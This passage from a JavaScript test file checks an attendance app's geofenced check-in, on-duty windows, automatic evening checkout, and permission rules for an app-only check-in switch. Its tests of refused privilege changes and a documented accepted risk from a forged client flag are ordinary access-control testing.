    await w.db.addZone({ by: w.hr, name: 'Head office', ...HQ });
    await od(w, w.e1);                                  // approved 11:00-15:00 today
    await od(w, w.e2, { status: 'pending' });
    await od(w, w.e4, { status: 'rejected' });
    await od(w, w.free, { day: '2026-12-17' });         // tomorrow's
    // A supervisor may mark a day OD on the sheet (owner rule), but that is a mark, not an approved window: it opens no zone.
    await call(w, w.sup, 'save_day', { p_date: D, p_rows: [{ employee_id: w.e2.id, status: 'OD' }] });
    assert.equal((await w.db.sql('select status from public.attendance where employee_id = $1 and att_date = $2', [w.e2.id, D]))[0]?.status, 'OD');
    for (const who of [w.e2, w.e4, w.free, w.sup]) await rejectsWith(call(w, who, 'check_in', pos(SITE), '12:00'), 'out_of_zone');
    await rejectsWith(call(w, w.e1, 'check_in', pos(SITE), '10:59'), 'out_of_zone');
    await rejectsWith(call(w, w.e1, 'check_in', pos(SITE), '15:01'), 'out_of_zone');
    await call(w, w.e1, 'check_in', pos(SITE), '12:00');
    for (const hm of ['12:30', '13:00', '14:00', '15:00:30']) await call(w, w.e1, 'ping_location', pos(SITE), hm);  // inside the window: never judged
    assert.equal(await checkOut(w, w.e1), null);
    await call(w, w.e1, 'ping_location', pos(SITE), '15:05');
    assert.equal(await checkOut(w, w.e1), null, 'one outside reading after the window is not enough');
    await call(w, w.e1, 'ping_location', pos(SITE), '15:30');
    assert.equal(await checkOut(w, w.e1), T('15:00'), 'stamped at the OD end, not at the readings');
    // An outside reading from before the window never counts after it: the first reading after the OD end starts afresh.
    await od(w, w.sup);
    await call(w, w.sup, 'check_in', pos(HQ), '10:00');
    await call(w, w.sup, 'ping_location', pos(SITE), '10:59');
    await call(w, w.sup, 'ping_location', pos(SITE), '15:05');
    assert.equal(await checkOut(w, w.sup), null, 'checked out on the first reading after the window, counting one from 10:59');
    // The evening jobs never stamp before the last ON, nor after 18:30.
    await od(w, w.hr2, { from: 600, to: 1110 });
    await od(w, w.hr, { from: 600, to: 720 });
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, on_at) values ($1, $3, $4, $4), ($2, $3, $5, $5)`,
      [w.hr2.id, w.hr.id, D, T('10:30'), T('16:00')]);
    await w.db.withClock(T('18:30:05'), () => w.db.sql('select private.auto_checkout()'));
    assert.equal(await checkOut(w, w.hr2), T('18:30'), 'a window to 18:30 closes at 18:30');
    assert.equal(await checkOut(w, w.hr), T('16:00'), 'ON again after the window: never before that ON');
  });

  test('RO-04 the evening jobs cut a day at the OD end only for people ping_location would check out (not WFH, with zones)', async (t) => {
    t.todo('S-22 finding 1: close_at cuts WFH people and people with no zones at the OD end; waiting for the master');
    const w = await world(t);
    await w.db.addZone({ by: w.sup2, name: 'Sia yard', scope: 'team', ...HQ });  // e4's only zone; wfh and e1 have none
    for (const who of [w.wfh, w.e1]) await od(w, who);
    await w.db.sql(`insert into public.checkins (employee_id, att_date, check_in, on_at) values ($1, $3, $4, $4), ($2, $3, $4, $4)`,
      [w.wfh.id, w.e1.id, D, T('11:30')]);
    await w.db.withClock(T('18:30:05'), () => w.db.sql('select private.auto_checkout()'));
    assert.equal(await checkOut(w, w.wfh), T('18:30'), 'WFH: ping_location never judges them, so nothing can show they stopped');
    assert.equal(await checkOut(w, w.e1), T('18:30'), 'no zone applies to them: check-in counts anywhere');
  });
});

// ---------- SA: Spec S4, the app-only switch and HR's website tick (THREAT_MODEL T-182, T-191; REVIEW S-24) ----------
describe('SA: app-only check-in (Spec S4)', { skip: SKIP }, () => {
  let realNow;
  beforeEach(() => {  // a Wednesday at 10:00 India time, as in Z
    realNow = Date.now;
    const offset = Date.parse('2026-12-16T04:30:00Z') - realNow();
    Date.now = () => realNow() + offset;
  });
  afterEach(() => { Date.now = realNow; });
  const at = (p, extra = {}) => ({ p_lat: p.lat, p_lng: p.lng, p_accuracy: 10, ...extra });
  const appOnly = (db, on) => db.exec(`create or replace function private.app_only() returns boolean language sql stable set search_path = '' as 'select ${on}'`);
  const rows = (db) => db.sql('select employee_id, by_app, check_out is null as on from public.checkins order by id');

  test('SA-01 with the switch on, only p_app = true or HR\'s tick checks in; the refusal comes first and writes nothing; a forged p_app is the accepted T-182', async (t) => {
    const w = await world(t);
    await w.db.addZone({ by: w.hr, name: 'Head office', ...HQ });
    await appOnly(w.db, true);
    for (const extra of [{}, { p_app: false }, { p_app: null }]) await rejectsWith(w.db.rpc(w.e1, 'check_in', at(HQ, extra)), 'use_app');
    await rejectsWith(w.db.rpc(w.e1, 'check_in', at(north(HQ, 5000))), 'use_app');            // before out_of_zone: says nothing about where zones are
    await rejectsWith(w.db.rpc(w.e1, 'check_in', { p_lat: 'NaN', p_lng: 0, p_accuracy: 0 }), 'use_app');
    await rejectsWith(w.db.rpc(w.wfh, 'check_in', at(north(HQ, 5000))), 'use_app', 'WFH needs the app too');
    await denied(w.db.rpc('anon', 'check_in', at(HQ, { p_app: true })));
    assert.deepEqual(await rows(w.db), []);
    // A browser can send p_app: true itself. Accepted (T-182): the day is then an app day, which S5 closes when no reading comes.
    await w.db.rpc(w.e1, 'check_in', at(HQ, { p_app: true }));
    await w.db.sql('update public.profiles set web_checkin = true where id = $1', [w.e2.id]);
    await w.db.rpc(w.e2, 'check_in', at(HQ));
    assert.deepEqual((await rows(w.db)).map((r) => [r.employee_id, r.by_app]), [[w.e1.id, true], [w.e2.id, false]]);
    // by_app follows every ON: an app day switched OFF and ON again from the website (ticked) is a website day now.
    await w.db.sql('update public.profiles set web_checkin = true where id = $1', [w.e1.id]);
    await w.db.rpc(w.e1, 'check_out', at(HQ));
    await w.db.rpc(w.e1, 'check_in', at(HQ));
    assert.equal((await rows(w.db))[0].by_app, false);
    // Switch off: the website checks in as before, for anyone.
    await appOnly(w.db, false);
    assert.equal((await w.db.rpc(w.e4, 'check_in', at(HQ))).by_app, false);
    // The switch is the owner's: nobody signed in may call or replace it, and others' check-in lists do not show by_app.
    for (const who of ['anon', w.e1, w.hr]) {
      await denied(w.db.query(who, 'select private.app_only()'));
      await denied(w.db.query(who, "create or replace function private.app_only() returns boolean language sql as 'select false'"));
    }
    const d = await w.db.today();
    for (const r of await w.db.rpc(w.hr, 'get_checkins', { p_from: d, p_to: d })) assert.ok(!('by_app' in r), 'by_app in get_checkins');
  });

  test('SA-10 web_checkin: only HR sets it, through upsert_employee, audited; no one sets it on a profile directly or by any other RPC', async (t) => {
    const w = await world(t);
    for (const who of [w.sup, w.e1, w.free]) await rejectsWith(w.db.rpc(who, 'upsert_employee', { p: { id: who.id, web_checkin: true } }), 'forbidden');
    await denied(w.db.rpc('anon', 'upsert_employee', { p: { id: w.e1.id, web_checkin: true } }));
    for (const who of ['anon', w.e1, w.sup, w.hr]) await denied(w.db.query(who, `update public.profiles set web_checkin = true where id = '${w.e1.id}'`));
    assert.deepEqual((await w.db.sql('select count(*)::int as n from public.profiles where web_checkin')), [{ n: 0 }]);
    await w.db.rpc(w.hr, 'upsert_employee', { p: { id: w.e1.id, web_checkin: true } });
    const [a] = await w.db.sql(`select changed_by, old_value, new_value from public.attendance_audit where action = 'profile_change' and employee_id = $1 order by id desc limit 1`, [w.e1.id]);
    assert.equal(a.changed_by, w.hr.id);
    assert.match(a.old_value + a.new_value, /web_checkin/);
    // Only save_profile (upsert_employee) writes the column: the import's key list leaves it out.
    const sql = readFileSync(new URL('../supabase/schema.sql', import.meta.url), 'utf8');
    const writes = [...sql.matchAll(/^\s*web_checkin\s*=/gm)].length + [...sql.matchAll(/set web_checkin\b/g)].length;
    assert.equal(writes, 1);
    await w.db.rpc(w.hr, 'import_employees', { p: [{ emp_code: w.e2.profile.emp_code, full_name: w.e2.profile.full_name, email: w.e2.profile.email, web_checkin: true }] }).catch(() => null);
    assert.equal((await w.db.sql('select web_checkin from public.profiles where id = $1', [w.e2.id]))[0].web_checkin, false, 'the import set the tick');
  });

  test('SA-10b HR never ticks themselves for the website (as T-191 planned); another HR\'s tick needs the owner', async (t) => {
    t.todo('S-24 finding 1: upsert_employee lets any HR set web_checkin on themselves and on other HR (wfh_eligible works the same today); waiting for the master');
    const w = await world(t);
    await rejectsWith(w.db.rpc(w.hr, 'upsert_employee', { p: { id: w.hr.id, web_checkin: true } }), 'forbidden');
    await rejectsWith(w.db.rpc(w.hr, 'upsert_employee', { p: { id: w.hr2.id, web_checkin: true } }), 'owner_only');
  });
});
